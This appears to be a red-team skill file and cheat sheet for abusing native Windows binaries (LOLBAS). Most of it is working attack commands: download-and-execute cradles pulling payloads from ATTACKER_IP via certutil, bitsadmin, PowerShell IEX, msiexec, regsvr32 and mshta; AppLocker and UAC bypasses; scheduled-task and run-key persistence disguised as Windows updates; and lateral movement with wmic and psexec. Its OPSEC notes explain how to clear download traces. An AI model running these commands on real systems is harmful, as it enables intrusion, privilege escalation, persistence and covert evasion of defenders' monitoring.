---
name: "lolbas-living-off-land"
description: "Reference wiki for Living Off the Land Binaries, Scripts, and Libraries — native Windows tools usable for attack TTPs."
tags: ["red-team", "lolbas", "evasion", "windows", "reference"]
---
# lolbas-living-off-land
Living Off the Land Binaries, Scripts, and Libraries (LOLBAS) — catalog of native Windows executables, scripts, and DLLs that can be abused for execution, download, persistence, lateral movement, and evasion.

## When to use
- "Find native Windows way to download a file" / "execute without dropping EXE" / "bypass AppLocker"
- When AV/EDR blocks your tools — use built-in Windows binaries instead
- AppLocker/WDAC bypass research
- Finding signed Microsoft binaries to proxy execution
- Discovering download cradles, code execution, persistence, and lateral movement primitives
- Defense evasion — blend in with normal Windows activity

## Prerequisites
- No installation required — these are built-in Windows tools
- Browser access for wiki: https://lolbas-project.github.io
- Offline reference: bookmark or cache the wiki
- Knowledge of which binaries are available on target (varies by Windows version)

## Core commands

```powershell
# --- DOWNLOAD / TRANSFER ---

# certutil — download file from URL
certutil -urlcache -split -f http://ATTACKER_IP:8080/tool.exe C:\Windows\Temp\tool.exe

# certutil — encode/decode (bypass content inspection)
certutil -encode C:\Windows\Temp\tool.exe C:\Windows\Temp\tool.b64
certutil -decode C:\Windows\Temp\tool.b64 C:\Windows\Temp\tool.exe

# bitsadmin — background download
bitsadmin /transfer job1 http://ATTACKER_IP:8080/tool.exe C:\Windows\Temp\tool.exe

# PowerShell — download and execute in memory
IEX (New-Object Net.WebClient).DownloadString('http://ATTACKER_IP:8080/payload.ps1')

# PowerShell — download file
(New-Object Net.WebClient).DownloadFile('http://ATTACKER_IP:8080/tool.exe','C:\Windows\Temp\tool.exe')

# msiexec — download and install MSI
msiexec /q /i http://ATTACKER_IP:8080/payload.msi

# regsvr32 — download and execute COM scriptlet (squiblydoo)
regsvr32 /s /n /u /i:http://ATTACKER_IP:8080/payload.sct scrobj.dll

# --- EXECUTION ---

# mshta — execute HTA file (scriptlet execution)
mshta http://ATTACKER_IP:8080/payload.hta
mshta vbscript:Execute("CreateObject(""Wscript.Shell"").Run ""powershell -enc BASE64"":close")

# rundll32 — execute DLL or JavaScript
rundll32 javascript:"\..\mshtml,RunHTMLApplication ";document.write();new%20ActiveXObject("WScript.Shell").Run("cmd.exe");

# wscript / cscript — execute VBScript/JScript
wscript C:\Windows\Temp\payload.vbs
cscript C:\Windows\Temp\payload.js

# regsvcs / regasm — execute .NET assembly
regsvcs C:\Windows\Temp\payload.dll
regasm /u C:\Windows\Temp\payload.dll

# installutil — execute .NET assembly (UAC bypass)
C:\Windows\Microsoft.NET\Framework64\v4.0.30319\installutil.exe /logfile= /LogToConsole=false /U C:\Windows\Temp\payload.dll

# wmic — execute process (local or remote)
wmic process call create "cmd.exe /c whoami > C:\temp\out.txt"
wmic /node:TARGET_IP /user:DOMAIN\Admin /password:Password process call create "cmd.exe"

# --- PERSISTENCE ---

# schtasks — create scheduled task
schtasks /create /tn "WindowsUpdate" /tr "powershell -WindowStyle Hidden -File C:\temp\payload.ps1" /sc daily /st 09:00 /ru SYSTEM

# reg — add run key
reg add "HKCU\Software\Microsoft\Windows\CurrentVersion\Run" /v "UpdateService" /t REG_SZ /d "C:\temp\payload.exe" /f

# --- PRIVILEGE ESCALATION / UAC BYPASS ---

# fodhelper — UAC bypass (Windows 10)
New-Item "HKCU:\Software\Classes\ms-settings\Shell\Open\command" -Force
Set-ItemProperty "HKCU:\Software\Classes\ms-settings\Shell\Open\command" -Name "(default)" -Value "cmd.exe /c whoami > C:\temp\uac.txt" -Force
Set-ItemProperty "HKCU:\Software\Classes\ms-settings\Shell\Open\command" -Name "DelegateExecute" -Value "" -Force
Start-Process "C:\Windows\System32\fodhelper.exe" -WindowStyle Hidden

# --- LATERAL MOVEMENT ---

# winrm / Enter-PSSession
Enter-PSSession -ComputerName TARGET -Credential (Get-Credential)

# psexec (Sysinternals — Microsoft signed)
psexec.exe \\TARGET_IP -u DOMAIN\Admin -p Password cmd.exe
```

## GoBag offline path
Reference wiki only — no binary needed. Cache offline at:
`D:\GoBag\09_SOFTWARE\Security_Tools\lolbas-reference\`
- Online: https://lolbas-project.github.io
- GitHub: https://github.com/LOLBAS-Project/LOLBAS

## OPSEC notes
- LOLBAS techniques use signed Microsoft binaries — bypass application whitelisting
- Many LOLBAS techniques are now detectable by modern EDR (behavioral signatures)
- certutil downloads are logged in its cache — clear with `certutil -urlcache -split -f * delete`
- mshta/regsvr32/rundll32 COM execution is heavily monitored in modern environments
- bitsadmin transfers create entries in BITS job database
- PowerShell ExecutionPolicy bypass via `-enc` is logged with Script Block Logging enabled
- Combine with atomic-red-team for testing detection coverage

## Keychain keys needed
- None

## Related skills
- atomic-red-team
- peass-privesc
- gtfobins-unix
- hacktricks-wiki
